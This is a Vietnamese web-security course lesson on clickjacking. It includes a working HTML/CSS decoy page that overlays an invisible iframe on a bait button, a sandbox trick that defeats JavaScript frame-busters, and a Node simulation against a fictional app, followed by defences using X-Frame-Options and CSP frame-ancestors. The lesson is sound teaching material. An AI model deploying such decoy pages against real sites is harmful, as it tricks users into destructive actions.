<p><strong>Nếu một lập trình viên nói: "Mình đã gắn Synchronizer CSRF token cho mọi form từ Bài 5.1 rồi — Clickjacking làm sao đụng vào được?"</strong> Đây là một trong những hiểu lầm phổ biến nhất về bảo mật web! Trong CSRF, trang của kẻ xấu phải <em>giả mạo</em> request từ bên ngoài mà không mở giao diện thật của bạn, nên token CSRF chặn được. Còn trong Clickjacking, trình duyệt tải <strong>chính trang web thật của bạn</strong> vào trong iframe — bên trong form HTML thật đó đã có sẵn token CSRF hợp lệ, mới tinh do chính server của bạn cấp! Khi nạn nhân bấm chuột, họ đang bấm thật trên giao diện thật của bạn cùng token CSRF hợp lệ của chính bạn.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Nạn nhân có phiên hoạt động trong khung</span><span class="lz-d">Sinh viên <code>an_sv</code> đang đăng nhập tại <code>https://app.labflow.vn</code>, <strong>và</strong> thao tác đích chạy được trong iframe (do cookie đặt <code>SameSite=None</code>, trang mồi nằm cùng site như subdomain anh em, hoặc trang không cần cookie phiên).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kẻ xấu chồng iframe tàng hình</span><span class="lz-d"><code>https://free-voucher.example</code> đặt nút mồi dễ thấy ở <code>z-index: 1</code> và chồng thẻ <code>&lt;iframe&gt;</code> chứa LabFlow gần như trong suốt ở <code>z-index: 2</code> khớp đúng toạ độ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Nạn nhân bấm vào nút mồi</span><span class="lz-d"><code>an_sv</code> nhắm bấm nút "Nhận voucher miễn phí", nhưng cú bấm bị lớp kính tàng hình bên trên chặn lại — rơi thẳng vào nút "Xác nhận huỷ phòng" thật của LabFlow.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Giao diện thật gửi kèm CSRF token</span><span class="lz-d">Chính trang LabFlow gửi <code>POST /api/bookings/42/delete</code> kèm token CSRF hợp lệ nằm sẵn trong DOM. Server không phân biệt được cú bấm bị đánh tráo và xoá luôn lịch đặt phòng.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-3-clickjacking-a1.webp" alt="Cơ chế tấn công Clickjacking: một khung iframe gần như trong suốt chứa nút xoá màu đỏ nhạy cảm được chồng khít ngay phía trên nút nhận thưởng màu xanh, khiến cú bấm chuột của người dùng rơi vào nút ẩn bên trên."></p>
<p><em>Hình trên:</em> cấu trúc "bánh kẹp hai lớp" đằng sau mọi vụ Clickjacking. Hãy để ý: kẻ xấu không hề phá mật khẩu của bạn, không chèn mã JavaScript vào trang bạn (khác XSS), và không cần đoán token CSRF — kẻ xấu cướp chính <em>đôi mắt và con trỏ chuột</em> của người dùng.</p>

<p><strong>Đặt Clickjacking cạnh CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) và XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>)</strong> để không bao giờ nhầm khi review code hay đi phỏng vấn:</p>
<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th>XSS (Bài 2.1)</th>
      <th>CSRF (Bài 5.1)</th>
      <th>Clickjacking (Bài này)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Cách đòn tấn công diễn ra</td>
      <td>JavaScript của kẻ xấu chạy <em>bên trong</em> nguồn gốc (origin) trang bạn</td>
      <td>Trang kẻ xấu âm thầm bắn một HTTP request giả ở nền</td>
      <td>Kẻ xấu chồng trang thật của bạn vào <code>&lt;iframe&gt;</code> ẩn để cướp cú bấm thật</td>
    </tr>
    <tr>
      <td>Nạn nhân có cần bấm không?</td>
      <td>Thường không (tự chạy khi tải trang)</td>
      <td>Không (form tự submit hoặc link ngầm)</td>
      <td><strong>Có</strong> — ít nhất một cú click chuột, chạm màn hình hoặc kéo-thả</td>
    </tr>
    <tr>
      <td>Token CSRF có chặn được không?</td>
      <td>Không</td>
      <td><strong>Có</strong></td>
      <td><strong>Không</strong> — trang thật nằm trong iframe đã có sẵn token CSRF hợp lệ!</td>
    </tr>
    <tr>
      <td><code>SameSite=Lax</code> có chặn được không?</td>
      <td>Không</td>
      <td>Phần lớn (còn 5 điểm mù)</td>
      <td>Hỗ trợ chặn cookie khác site, <strong>KHÔNG</strong> chặn được <code>SameSite=None</code>, subdomain cùng site hay luồng không cần cookie</td>
    </tr>
    <tr>
      <td>Lớp phòng thủ chính</td>
      <td>Mã hoá đầu ra + làm sạch HTML + Strict CSP</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code>/<code>Origin</code> + token CSRF</td>
      <td><code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> dự phòng + <code>SameSite</code> + <code>Sec-Fetch-Dest</code></td>
    </tr>
  </tbody>
</table>

<p>Đây là hình dáng một trang mồi Clickjacking tối giản bằng HTML và CSS thuần (đoạn PoC — <em>Proof of Concept</em>, bằng chứng khai thác — chỉ để minh hoạ, không chạy trong Node; để ý cách dùng các class CSS căn khung iframe tàng hình đè khít lên nút xanh):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Đặt trên https://free-voucher.example/voucher (chỉ minh hoạ cơ chế) --&gt;</span>
&lt;style&gt;
  .stage { position: relative; width: 420px; height: 340px; }
  .decoy-btn {
    position: absolute; left: 140px; top: 260px; width: 220px; height: 44px;
    background: #16a34a; color: #ffffff; z-index: 1;
  }
  .victim-frame {
    position: absolute; left: 0; top: 0; width: 420px; height: 340px;
    border: 0; opacity: 0.0001; z-index: 2;
  }
&lt;/style&gt;
&lt;div class="stage"&gt;
  &lt;button class="decoy-btn" type="button"&gt;Nhận voucher trà sữa 0đ!&lt;/button&gt;
  &lt;iframe class="victim-frame"
          src="https://app.labflow.vn/account/delete-booking?id=42"&gt;&lt;/iframe&gt;
&lt;/div&gt;</code></pre>

<h3>2. Thấy tận mắt trên máy bạn: vì sao cả token CSRF lẫn JS frame-buster đều thất thủ</h3>
<p>Trước khi dựng lá chắn đúng chuẩn, hãy chạy <strong>Demo 1</strong> (<code>chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code>) bằng Node.js thuần (không cần cài gói npm nào). Script này chứng minh hai sự thật làm hầu hết lập trình viên mới giật mình:</p>
<ol>
  <li><strong>Đòn 1:</strong> Dù tuyến <code>POST /api/bookings/42/delete</code> của LabFlow kiểm tra nghiêm ngặt token CSRF theo phiên, cú bấm chuột của nạn nhân lại rơi vào chính nút thật của LabFlow bên trong iframe tàng hình — nên LabFlow tự gửi token CSRF thật của mình và xoá sạch lịch phòng #42!</li>
  <li><strong>Đòn 2:</strong> Giả sử lập trình viên thử chiêu cũ gọi là <strong>JS frame-buster</strong> (<em>đoạn mã JavaScript tự phá khung</em>): <code>if (window.top !== window.self) { window.top.location = window.self.location; }</code>. Kẻ xấu chỉ cần thêm <strong>đúng một thuộc tính HTML</strong> — <code>sandbox="allow-forms"</code> (hoặc <code>sandbox="allow-forms allow-scripts"</code> mà bỏ <code>allow-top-navigation</code>) — vào thẻ <code>&lt;iframe&gt;</code>! Chính cơ chế hộp cát (<em>sandbox</em>) của trình duyệt sẽ nghe lời kẻ xấu, cấm chạy JavaScript hoặc cấm điều hướng cửa sổ cha, vô hiệu hoá hoàn toàn frame-buster mà vẫn cho form HTML gửi lệnh xoá lịch phòng #43!</li>
</ol>
<div class="callout warn"><strong>Điều kiện quan trọng trên trình duyệt hiện đại:</strong> Chỉ đăng nhập sẵn thôi là <em>chưa đủ</em> để Clickjacking khác site tự chạy, vì trình duyệt ngày nay mặc định cookie không khai báo thuộc tính là <code>SameSite=Lax</code> — không đính kèm cookie phiên vào <code>&lt;iframe&gt;</code> khác site. Để tấn công thành công, cần ít nhất một trong ba tiền đề: (1) cookie đặt <code>SameSite=None</code> (như Demo 1 cố ý dựng bên dưới), (2) kẻ xấu đặt trang mồi ở <strong>cùng site</strong> (ví dụ subdomain anh em), hoặc (3) trang đích thực hiện hành động không cần cookie phiên (như form công khai hay bước trung gian không đòi cookie). Như bạn sẽ thấy ở <strong>Mục 4 (Tầng 3)</strong>, <code>SameSite</code> chỉ là lớp đệm phụ — tuyệt đối không thay thế được <code>CSP: frame-ancestors</code>.</div>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu tại chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</span>
<span class="tok-comment">// App LabFlow cố ý có lỗ hổng chạy trong RAM chứng minh:</span>
<span class="tok-comment">// 1. Token CSRF hợp lệ KHÔNG chặn được Clickjacking.</span>
<span class="tok-comment">// 2. Đoạn JS frame-buster bị vô hiệu hoá bởi &lt;iframe sandbox="allow-forms"&gt;.</span>

const state = {
  bookings: new Map([
    ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
    ['43', { id: '43', owner: 'an_sv', room: 'Lab B302', status: 'ACTIVE' }],
  ]),
  sessions: new Map([
    ['sid-an-5301', { user: 'an_sv', csrfToken: 'csrf-real-token-98a7b6', sameSite: 'None' }],
  ]),
};

function renderVulnerableLabFlowPage(bookingId, sessionId, { includeJsFrameBuster = false } = {}) {
  const session = state.sessions.get(sessionId);
  if (!session) return { status: 401, headers: {}, body: 'Unauthorized' };
  const booking = state.bookings.get(bookingId);
  if (!booking) return { status: 404, headers: {}, body: 'Booking not found' };

  return {
    status: 200,
    headers: {
      'content-type': 'text/html; charset=utf-8',
      <span class="tok-comment">// LỖI: Thiếu Content-Security-Policy: frame-ancestors 'none'</span>
      <span class="tok-comment">// LỖI: Thiếu X-Frame-Options: DENY</span>
    },
    jsFrameBuster: includeJsFrameBuster,
    button: {
      label: 'Xac nhan huy phong ' + booking.room,
      rect: { x: 140, y: 260, w: 220, h: 44 },
      action: 'POST /api/bookings/' + booking.id + '/delete',
      csrfToken: session.csrfToken, <span class="tok-comment">// Token CSRF thật nằm sẵn trong chính HTML của LabFlow!</span>
    },
  };
}

function handleDeleteBooking({ bookingId, sessionId, csrfToken }) {
  const session = state.sessions.get(sessionId);
  if (!session) return { status: 401, error: 'NO_SESSION' };
  if (csrfToken !== session.csrfToken) return { status: 403, error: 'INVALID_CSRF_TOKEN' };

  const booking = state.bookings.get(bookingId);
  if (!booking || booking.owner !== session.user) return { status: 404, error: 'NOT_FOUND' };

  booking.status = 'DELETED';
  return { status: 200, message: 'Booking #' + booking.id + ' (' + booking.room + ') DELETED' };
}

function simulateClickjackingAttack({
  scenarioName, attackerOrigin, iframeSandbox, bookingId, includeJsFrameBuster, userClickPoint,
}) {
  console.log('&#92;n=== ' + scenarioName + ' ===');
  const sessionId = 'sid-an-5301';
  const session = state.sessions.get(sessionId);
  const page = renderVulnerableLabFlowPage(bookingId, sessionId, { includeJsFrameBuster });

  const hasFrameAncestors = Boolean(page.headers['content-security-policy']);
  const hasXfo = Boolean(page.headers['x-frame-options']);
  console.log('Attacker page :', attackerOrigin + '/voucher');
  console.log('Target headers: CSP=' + (hasFrameAncestors ? page.headers['content-security-policy'] : '(missing)') +
    ' | XFO=' + (hasXfo ? page.headers['x-frame-options'] : '(missing)'));
  console.log('Cookie policy : SameSite=' + session.sameSite + ' (attached inside cross-site iframe)');

  if (page.jsFrameBuster) {
    const scriptsAllowed = !iframeSandbox || iframeSandbox.includes('allow-scripts');
    const topNavAllowed = !iframeSandbox || iframeSandbox.includes('allow-top-navigation');
    if (scriptsAllowed &amp;&amp; topNavAllowed) {
      console.log('JS frame-buster: top.location redirect SUCCEEDED -&gt; attack stopped');
      return;
    }
    console.log('JS frame-buster: NEUTRALIZED by iframe sandbox="' + iframeSandbox + '" (top navigation blocked)');
  }

  const b = page.button.rect;
  const hitRealButton =
    userClickPoint.x &gt;= b.x &amp;&amp; userClickPoint.x &lt;= b.x + b.w &amp;&amp;
    userClickPoint.y &gt;= b.y &amp;&amp; userClickPoint.y &lt;= b.y + b.h;

  console.log('Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)');
  console.log('Victim clicks : (' + userClickPoint.x + ', ' + userClickPoint.y + ') -&gt; hits invisible LabFlow button "' + page.button.label + '"? ' + hitRealButton);

  if (hitRealButton) {
    const res = handleDeleteBooking({ bookingId, sessionId, csrfToken: page.button.csrfToken });
    console.log('CSRF check    : PASSED (token="' + page.button.csrfToken + '" came from LabFlow own DOM)');
    console.log('Server result : HTTP ' + res.status + ' -&gt; ' + res.message);
  }
}

simulateClickjackingAttack({
  scenarioName: 'Attack 1: Invisible iframe defeats a CSRF-protected button',
  attackerOrigin: 'https://free-voucher.example',
  iframeSandbox: null, bookingId: '42', includeJsFrameBuster: false, userClickPoint: { x: 210, y: 280 },
});
simulateClickjackingAttack({
  scenarioName: 'Attack 2: sandbox="allow-forms" kills JavaScript frame-busting',
  attackerOrigin: 'https://free-voucher.example',
  iframeSandbox: 'allow-forms', bookingId: '43', includeJsFrameBuster: true, userClickPoint: { x: 210, y: 280 },
});

console.log('&#92;nFinal booking states in LabFlow DB:');
for (const b of state.bookings.values()) {
  console.log('  #' + b.id + ' | ' + b.room + ' | owner=' + b.owner + ' | status=' + b.status);
}</code></pre>
<p>Output thật khi chạy <code>node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code>:</p>
<div class="out">=== Attack 1: Invisible iframe defeats a CSRF-protected button ===
Attacker page : https://free-voucher.example/voucher
Target headers: CSP=(missing) | XFO=(missing)
Cookie policy : SameSite=None (attached inside cross-site iframe)
Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)
Victim clicks : (210, 280) -&gt; hits invisible LabFlow button "Xac nhan huy phong Lab B301"? true
CSRF check    : PASSED (token="csrf-real-token-98a7b6" came from LabFlow own DOM)
Server result : HTTP 200 -&gt; Booking #42 (Lab B301) DELETED

=== Attack 2: sandbox="allow-forms" kills JavaScript frame-busting ===
Attacker page : https://free-voucher.example/voucher
Target headers: CSP=(missing) | XFO=(missing)
Cookie policy : SameSite=None (attached inside cross-site iframe)
JS frame-buster: NEUTRALIZED by iframe sandbox="allow-forms" (top navigation blocked)
Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)
Victim clicks : (210, 280) -&gt; hits invisible LabFlow button "Xac nhan huy phong Lab B302"? true
CSRF check    : PASSED (token="csrf-real-token-98a7b6" came from LabFlow own DOM)
Server result : HTTP 200 -&gt; Booking #43 (Lab B302) DELETED

Final booking states in LabFlow DB:
  #42 | Lab B301 | owner=an_sv | status=DELETED
  #43 | Lab B302 | owner=an_sv | status=DELETED</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tin vào token CSRF hoặc đoạn JS tự phá khung (frame-buster) để chống Clickjacking.</strong> Token CSRF chỉ chứng minh request mang mã bí mật lấy từ giao diện của chính bạn; còn trong Clickjacking, nạn nhân đang bấm <em>ngay trên giao diện thật của bạn</em>! Trong khi đó, mọi đoạn JS kiểu <code>if (top !== self) top.location = self.location</code> đều bị vô hiệu hoá gọn gàng chỉ bằng <code>&lt;iframe sandbox="allow-forms"&gt;</code> (cấm JS chạy nhưng vẫn cho form HTML gửi đi) hoặc <code>sandbox="allow-scripts allow-forms"</code> (cho JS chạy nhưng âm thầm chặn lệnh đổi <code>top.location</code>!). Đừng bao giờ lấy JS phía client làm phòng tuyến chính chống Clickjacking — phải khoá bằng HTTP response header.</p></div>

<h3>3. Lá chắn thật ở tầng trình duyệt: X-Frame-Options và CSP frame-ancestors</h3>
<p>Vì kẻ xấu kiểm soát toàn bộ trang web bên ngoài, trọng tài <em>duy nhất</em> đáng tin chính là trình duyệt của nạn nhân — đọc <strong>HTTP response header</strong> từ server của bạn trước khi vẽ bất kỳ pixel nào vào trong <code>&lt;iframe&gt;</code>, <code>&lt;frame&gt;</code>, <code>&lt;embed&gt;</code> hay <code>&lt;object&gt;</code>. Có hai header phục vụ việc này, và bạn cần nắm rõ quan hệ giữa chúng:</p>

<h4>A. <code>X-Frame-Options</code> (header đời cũ từ năm 2009)</h4>
<p>Do Microsoft giới thiệu lần đầu trong Internet Explorer 8 rồi được chuẩn hoá ở RFC 7034, hiện nay <code>X-Frame-Options</code> chỉ còn hai giá trị hợp lệ:</p>
<ul>
  <li><code>X-Frame-Options: DENY</code> — cấm <strong>mọi</strong> trang web (kể cả chính trang của bạn!) nhúng phản hồi này vào khung.</li>
  <li><code>X-Frame-Options: SAMEORIGIN</code> — chỉ cho phép nhúng nếu các khung cha có đúng cùng <code>origin</code> (<em>nguồn gốc</em> = <code>scheme + host + port</code>) với trang bị nhúng.</li>
  <li><strong>Tuyệt đối KHÔNG dùng <code>X-Frame-Options: ALLOW-FROM https://partner.example</code>!</strong> Chỉ thị này đã <strong>lỗi thời</strong> và bị bỏ qua hoàn toàn trên Chrome, Firefox, Safari và Edge hiện đại. Nếu bạn chỉ gửi <code>ALLOW-FROM</code> mà không có CSP <code>frame-ancestors</code>, trình duyệt hiện đại coi như trang bạn <em>không có lớp chống Clickjacking nào cả</em>!</li>
</ul>

<h4>B. <code>Content-Security-Policy: frame-ancestors</code> (chuẩn hiện đại)</h4>
<p>Ở <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>, bạn đã học Content Security Policy (CSP — <em>Chính sách Bảo mật Nội dung</em>) để chống XSS và thấy chỉ thị <code>frame-ancestors</code> (<em>danh sách khung cha được phép</em>) trong bảng tổng quan. Giờ là lúc đào sâu đúng chỉ thị này. So với <code>X-Frame-Options</code>, <code>frame-ancestors</code> giải quyết cùng lúc bốn bài toán lớn:</p>
<ol>
  <li><strong>Cho phép linh hoạt theo danh sách đối tác:</strong> Bạn có thể cấm tất cả (<code>frame-ancestors 'none'</code>), chỉ cho chính mình (<code>frame-ancestors 'self'</code>), hoặc cho đúng vài cổng đối tác tin cậy (<code>frame-ancestors 'self' https://portal.fpt.edu.vn</code>) — điều mà <code>X-Frame-Options</code> bó tay.</li>
  <li><strong>Kiểm tra toàn bộ chuỗi khung cha (ancestor chain):</strong> Giả sử <code>evil.example</code> nhúng <code>portal.fpt.edu.vn</code>, rồi trang này lại nhúng <code>app.labflow.vn/embed/room-schedule</code>. Vì <code>frame-ancestors</code> rà soát <em>tất cả các khung bọc bên ngoài</em> lên tận tab cấp cao nhất, trình duyệt phát hiện <code>evil.example</code> ở đỉnh chuỗi và <strong>chặn đứng cả khung</strong>.</li>
  <li><strong>Thứ tự ưu tiên rõ ràng:</strong> Khi trình duyệt hiện đại thấy CSP <code>frame-ancestors</code>, nó <strong>tuân theo <code>frame-ancestors</code> và bỏ qua <code>X-Frame-Options</code></strong>. Nhờ đó bạn hoàn toàn yên tâm gửi kèm <code>X-Frame-Options: DENY</code> làm lớp dự phòng cho trình duyệt đời cổ trong khi trình duyệt mới chạy đúng theo <code>frame-ancestors</code>.</li>
  <li><strong>Triển khai êm bằng chế độ Report-Only:</strong> Hệt như <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>, khi tiếp quản một hệ thống cũ ở công ty mà chưa rõ cổng đối tác nào đang nhúng trang mình hợp pháp, bạn gửi trước <code>Content-Security-Policy-Report-Only: frame-ancestors 'self'; report-to csp-endpoint</code> để thu báo cáo thật rồi mới bật chế độ chặn!</li>
</ol>

<p><strong>Đặt hai header cạnh nhau để nhớ trọn đời:</strong></p>
<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th><code>X-Frame-Options</code></th>
      <th><code>CSP: frame-ancestors</code></th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Vị thế hiện nay</td>
      <td>Lớp dự phòng đời cũ (vẫn được hỗ trợ với <code>DENY</code> / <code>SAMEORIGIN</code>)</td>
      <td><strong>Chuẩn chính hiện đại</strong> (W3C CSP Level 2 / 3)</td>
    </tr>
    <tr>
      <td>Cấm nhúng hoàn toàn</td>
      <td><code>X-Frame-Options: DENY</code></td>
      <td><code>Content-Security-Policy: frame-ancestors 'none'</code></td>
    </tr>
    <tr>
      <td>Chỉ cho cùng nguồn gốc</td>
      <td><code>X-Frame-Options: SAMEORIGIN</code></td>
      <td><code>Content-Security-Policy: frame-ancestors 'self'</code></td>
    </tr>
    <tr>
      <td>Cho phép đối tác ngoài cụ thể</td>
      <td><strong>Không hỗ trợ</strong> (<code>ALLOW-FROM</code> lỗi thời &amp; bị bỏ qua)</td>
      <td><code>frame-ancestors 'self' https://portal.fpt.edu.vn</code></td>
    </tr>
    <tr>
      <td>Dùng được trong thẻ HTML <code>&lt;meta&gt;</code>?</td>
      <td><strong>Không</strong> — trình duyệt bỏ qua</td>
      <td><strong>Không</strong> — bị bỏ qua trong <code>&lt;meta&gt;</code>; BẮT BUỘC gửi qua HTTP header!</td>
    </tr>
    <tr>
      <td><code>default-src 'none'</code> có phủ hộ không?</td>
      <td>Không áp dụng</td>
      <td><strong>Không!</strong> <code>frame-ancestors</code> KHÔNG BAO GIỜ kế thừa từ <code>default-src</code></td>
    </tr>
    <tr>
      <td>Khi gửi đồng thời cả hai</td>
      <td>Bị bỏ qua trên trình duyệt hiện đại hỗ trợ <code>frame-ancestors</code></td>
      <td><strong>Chiếm quyền ưu tiên</strong> trên mọi trình duyệt hiện đại</td>
    </tr>
  </tbody>
</table>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-3-clickjacking-a2.webp" alt="So sánh giữa đoạn mã JavaScript chống nhúng khung dễ bị vô hiệu hoá bởi thuộc tính sandbox và nhúng khung lồng nhau, với phòng thủ đa lớp dùng CSP frame-ancestors kiểm tra toàn bộ chuỗi khung cha, X-Frame-Options dự phòng và cookie SameSite."></p>
<p><em>Hình trên:</em> Bên trái — đoạn JS tự phá khung mỏng manh bị nhốt gọn trong lồng <code>&lt;iframe sandbox&gt;</code> và lọt lưới trước khung nhúng lồng nhau. Bên phải — phòng thủ đa lớp hiện đại rà từng vòng khung cha bằng CSP <code>frame-ancestors</code>, có cửa phụ <code>X-Frame-Options</code> cho trình duyệt cũ và chốt khoá cookie <code>SameSite</code> ở tầng trong.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng <code>Content-Security-Policy: default-src 'self'</code> đã chặn được Clickjacking (hoặc đặt <code>frame-ancestors</code> trong thẻ <code>&lt;meta&gt;</code>).</strong> Theo đặc tả W3C CSP, <code>frame-ancestors</code> nằm trong nhóm chỉ thị đặc biệt <em>không bao giờ</em> kế thừa từ <code>default-src</code>. Một trang có <code>Content-Security-Policy: default-src 'none'</code> mà quên ghi <code>frame-ancestors</code> (và thiếu <code>X-Frame-Options</code>) vẫn bị <strong>mọi trang kẻ xấu nhúng thoải mái</strong>! Tương tự, đặt <code>frame-ancestors</code> hay <code>X-Frame-Options</code> vào thẻ HTML <code>&lt;meta http-equiv&gt;</code> sẽ bị trình duyệt bỏ qua trong im lặng. Luôn gửi chúng dưới dạng HTTP response header thật.</p></div>

<p>Hãy chứng minh từng quy tắc đặc tả trình duyệt đó ngay trên máy bạn bằng <strong>Demo 2</strong> (<code>chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code>). Xem bộ đánh giá xử lý 7 tình huống thực chiến hay bị nhầm nhất:</p>
<p><em>Giải thích cú pháp nhanh:</em> trong tệp script đầy đủ (và ở Demo 3), dòng <code>import { pathToFileURL } from 'node:url';</code> kết hợp với <code>if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href)</code> là cú pháp ES Modules chuẩn đa nền tảng của Node.js — <code>pathToFileURL</code> tự chuyển đúng đường dẫn Windows (<code>C:&#92;...</code>) và đường dẫn có dấu cách hay ký tự đặc biệt thành URL dạng <code>file:///...</code>. Nhờ đó vòng chạy thử luôn chạy đúng trên cả macOS, Linux lẫn Windows PowerShell khi bạn gõ trực tiếp (<code>node 02-...mjs</code>), còn khi Demo 3 hoặc Demo 4 <code>import</code> hàm <code>evaluateFramingDecision</code> để dùng lại thì phần in demo không tự chạy kèm.</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu tại chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</span>

import { pathToFileURL } from 'node:url';

function normalizeHeaders(headers = {}) {
  const out = {};
  for (const [k, v] of Object.entries(headers)) out[k.toLowerCase()] = String(v);
  return out;
}

function parseFrameAncestors(cspHeader) {
  if (!cspHeader) return null;
  const directives = cspHeader.split(';').map((d) =&gt; d.trim()).filter(Boolean);
  for (const dir of directives) {
    const tokens = dir.split(/&#92;s+/);
    if (tokens[0].toLowerCase() === 'frame-ancestors') return tokens.slice(1);
  }
  <span class="tok-comment">// QUAN TRỌNG: theo chuẩn W3C CSP3, frame-ancestors KHÔNG BAO GIỜ rơi về default-src!</span>
  return null;
}

function sourceMatchesOrigin(source, ancestorOrigin, targetOrigin) {
  const s = source.toLowerCase();
  if (s === "'none'") return false;
  if (s === "'self'") return ancestorOrigin === targetOrigin;
  if (s === '*') return ancestorOrigin.startsWith('http://') || ancestorOrigin.startsWith('https://');
  if (s === 'https:' || s === 'http:') return ancestorOrigin.startsWith(s + '//');
  if (!s.includes('*')) return ancestorOrigin.toLowerCase() === s;

  const targetUrl = new URL(ancestorOrigin);
  const match = s.match(/^(https?):&#92;/&#92;/&#92;*&#92;.(.+)$/);
  if (!match) return false;
  const [, scheme, suffix] = match;
  return (
    targetUrl.protocol === scheme + ':' &amp;&amp;
    targetUrl.hostname.endsWith('.' + suffix) &amp;&amp;
    targetUrl.hostname.length &gt; suffix.length + 1
  );
}

export function evaluateFramingDecision({
  targetOrigin, ancestorChain, httpHeaders = {}, metaTags = {}, supportsCspFrameAncestors = true,
}) {
  const headers = normalizeHeaders(httpHeaders);
  const metaIgnored = Boolean(metaTags.cspFrameAncestors || metaTags.xFrameOptions);

  <span class="tok-comment">// 1. Trình duyệt hiện đại: CSP frame-ancestors ghi đè hoàn toàn X-Frame-Options</span>
  if (supportsCspFrameAncestors) {
    const faSources = parseFrameAncestors(headers['content-security-policy']);
    if (faSources !== null) {
      if (faSources.includes("'none'")) {
        return { allowed: false, enforcedBy: "CSP frame-ancestors 'none'", metaIgnored };
      }
      for (const ancestor of ancestorChain) {
        const ok = faSources.some((src) =&gt; sourceMatchesOrigin(src, ancestor, targetOrigin));
        if (!ok) {
          return {
            allowed: false,
            enforcedBy: 'CSP frame-ancestors (rejected ancestor ' + ancestor + ')',
            metaIgnored,
          };
        }
      }
      return { allowed: true, enforcedBy: 'CSP frame-ancestors (all ancestors matched)', metaIgnored };
    }
  }

  <span class="tok-comment">// 2. Dự phòng sang X-Frame-Options khi thiếu frame-ancestors hoặc trình duyệt đời cũ</span>
  const xfo = (headers['x-frame-options'] || '').trim().toUpperCase();
  if (xfo === 'DENY') return { allowed: false, enforcedBy: 'X-Frame-Options: DENY', metaIgnored };
  if (xfo === 'SAMEORIGIN') {
    const allSame = ancestorChain.every((a) =&gt; a === targetOrigin);
    return {
      allowed: allSame,
      enforcedBy: allSame
        ? 'X-Frame-Options: SAMEORIGIN (all ancestors same-origin)'
        : 'X-Frame-Options: SAMEORIGIN (cross-origin ancestor blocked)',
      metaIgnored,
    };
  }
  if (xfo.startsWith('ALLOW-FROM')) {
    return {
      allowed: true,
      enforcedBy: 'IGNORED (X-Frame-Options ALLOW-FROM is obsolete in modern browsers)',
      metaIgnored,
    };
  }

  return { allowed: true, enforcedBy: 'NO_FRAMING_POLICY (framing allowed by default)', metaIgnored };
}

<span class="tok-comment">// Chỉ chạy 7 tình huống khi thực thi trực tiếp (chạy đúng cả macOS, Linux và Windows)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// ... chạy 7 tình huống in ra output thật bên dưới (bản đầy đủ ở chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs)</span>
}</code></pre>
<p>Output thật khi chạy <code>node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code>:</p>
<div class="out">Target origin: https://app.labflow.vn

1. Only default-src self (NO frame-ancestors, NO XFO)
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: NO_FRAMING_POLICY (framing allowed by default)
2. Obsolete X-Frame-Options: ALLOW-FROM on modern browser
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: IGNORED (X-Frame-Options ALLOW-FROM is obsolete in modern browsers)
3. Putting frame-ancestors inside HTML &lt;meta&gt; tag only
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: NO_FRAMING_POLICY (framing allowed by default) | &lt;meta&gt; ignored!
4. Nested iframe chain: evil -&gt; app.labflow.vn -&gt; target (frame-ancestors self)
  Ancestors: https://evil.example -&gt; https://app.labflow.vn
  Verdict  : BLOCK | Reason: CSP frame-ancestors (rejected ancestor https://evil.example)
5. Partner allowlist with frame-ancestors overrides X-Frame-Options: DENY
  Ancestors: https://portal.fpt.edu.vn
  Verdict  : ALLOW | Reason: CSP frame-ancestors (all ancestors matched)
6. Legacy browser (no CSP) falls back to X-Frame-Options: DENY
  Ancestors: https://evil.example
  Verdict  : BLOCK | Reason: X-Frame-Options: DENY
7. Production default: frame-ancestors none + X-Frame-Options DENY
  Ancestors: https://evil.example
  Verdict  : BLOCK | Reason: CSP frame-ancestors 'none'</div>

